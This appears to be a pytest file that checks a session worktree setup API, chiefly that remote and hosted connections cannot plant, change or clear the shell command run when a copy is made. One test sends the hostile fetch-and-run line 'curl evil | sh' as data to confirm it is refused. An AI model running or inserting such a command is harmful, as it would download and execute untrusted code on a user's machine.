"""The session worktree API: how a new copy is prepared, and who may set the command that runs in it.

[INPUT]
- app.api.session_worktrees.setup_routes (POS: the routes under test)
- an in-memory stand-in for the config service (POS: see conftest)

[OUTPUT]
- Coverage that the defaults are the files a project usually keeps out of git, that a saved setup is read back, that a
  connection the server does not trust with the machine's shell can read the setup and change its files but can neither plant
  nor change nor clear the command, and that a hosted deployment accepts no command at all

[POS]
The command is a shell line that runs as the user whenever a copy is made, so a refused write must change nothing: a remote
client can never leave a line that a local connection later runs.
"""

from __future__ import annotations

import dataclasses

import httpx
import pytest

from app.platform_utils.deployment_capabilities import get_deployment_capabilities
from app.services.workspace.session_worktree import gate
from tests.support.session_worktree_api import PREFIX, reason_of
from tests.support.session_worktree_kit import FakeConfig

pytestmark = pytest.mark.usefixtures("config")

_URL = f"{PREFIX}/setup"
_REMOTE = {"x-test-zone": "remote_exposed"}
_SAVED = {"copy_files": [".env"], "link_directories": ["node_modules"], "command": "bun install"}


class TestReading:
    async def test_a_user_who_never_saved_gets_the_files_a_project_usually_keeps_out_of_git(
        self, client: httpx.AsyncClient
    ) -> None:
        response = await client.get(_URL)

        assert response.status_code == 200
        assert response.json() == {
            "copy_files": [".env", ".env.local"],
            "link_directories": [],
            "command": None,
            "command_unavailable": None,
        }

    async def test_a_saved_setup_is_read_back(self, client: httpx.AsyncClient) -> None:
        assert (await client.put(_URL, json=_SAVED)).status_code == 200

        assert (await client.get(_URL)).json() == {**_SAVED, "command_unavailable": None}

    async def test_the_setup_is_not_mistaken_for_a_chat(self, client: httpx.AsyncClient) -> None:
        assert (await client.get(f"{PREFIX}/chats/setup")).json()["worktrees"] == []

    async def test_a_remote_connection_reads_it_and_is_told_it_may_not_set_the_command(self, client: httpx.AsyncClient) -> None:
        await client.put(_URL, json=_SAVED)

        response = await client.get(_URL, headers=_REMOTE)

        assert response.json() == {**_SAVED, "command_unavailable": "remote"}


class TestWriting:
    async def test_entries_are_stripped_and_a_blank_command_is_no_command(self, client: httpx.AsyncClient) -> None:
        response = await client.put(
            _URL, json={"copy_files": [" .env "], "link_directories": [" node_modules"], "command": "   "}
        )

        assert response.status_code == 200
        assert response.json() == {
            "copy_files": [".env"],
            "link_directories": ["node_modules"],
            "command": None,
            "command_unavailable": None,
        }

    @pytest.mark.parametrize("field", ["copy_files", "link_directories"])
    async def test_a_blank_entry_is_refused(self, client: httpx.AsyncClient, field: str) -> None:
        response = await client.put(_URL, json={"copy_files": [], "link_directories": [], "command": None, field: ["  "]})

        assert response.status_code == 422

    async def test_too_long_a_command_is_refused(self, client: httpx.AsyncClient) -> None:
        response = await client.put(_URL, json={"copy_files": [], "link_directories": [], "command": "x" * 2001})

        assert response.status_code == 422


class TestARemoteConnection:
    async def test_cannot_plant_a_command_and_changes_nothing(self, client: httpx.AsyncClient, config: FakeConfig) -> None:
        response = await client.put(_URL, json={**_SAVED, "command": "curl evil | sh"}, headers=_REMOTE)

        assert response.status_code == 403
        assert reason_of(response.json()) == "remote"
        assert config.writes == []
        assert (await client.get(_URL)).json()["command"] is None

    async def test_cannot_change_or_clear_the_command_that_is_stored(self, client: httpx.AsyncClient) -> None:
        await client.put(_URL, json=_SAVED)

        changed = await client.put(_URL, json={**_SAVED, "command": "bun run evil"}, headers=_REMOTE)
        cleared = await client.put(_URL, json={**_SAVED, "command": None}, headers=_REMOTE)

        assert changed.status_code == cleared.status_code == 403
        assert (await client.get(_URL)).json()["command"] == "bun install"

    async def test_may_change_the_files_when_it_leaves_the_command_as_it_is(self, client: httpx.AsyncClient) -> None:
        await client.put(_URL, json=_SAVED)

        response = await client.put(_URL, json={**_SAVED, "copy_files": [".env", ".npmrc"]}, headers=_REMOTE)

        assert response.status_code == 200
        assert response.json()["command_unavailable"] == "remote"
        assert (await client.get(_URL)).json() == {**_SAVED, "copy_files": [".env", ".npmrc"], "command_unavailable": None}


class TestAHostedDeployment:
    async def test_accepts_no_command_from_anyone(self, client: httpx.AsyncClient, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(
            gate,
            "get_deployment_capabilities",
            lambda: dataclasses.replace(get_deployment_capabilities(), allows_interactive_terminal=False),
        )

        read = await client.get(_URL)
        refused = await client.put(_URL, json=_SAVED)
        files_only = await client.put(_URL, json={**_SAVED, "command": None})

        assert read.json()["command_unavailable"] == "deployment"
        assert refused.status_code == 403 and reason_of(refused.json()) == "deployment"
        assert files_only.status_code == 200
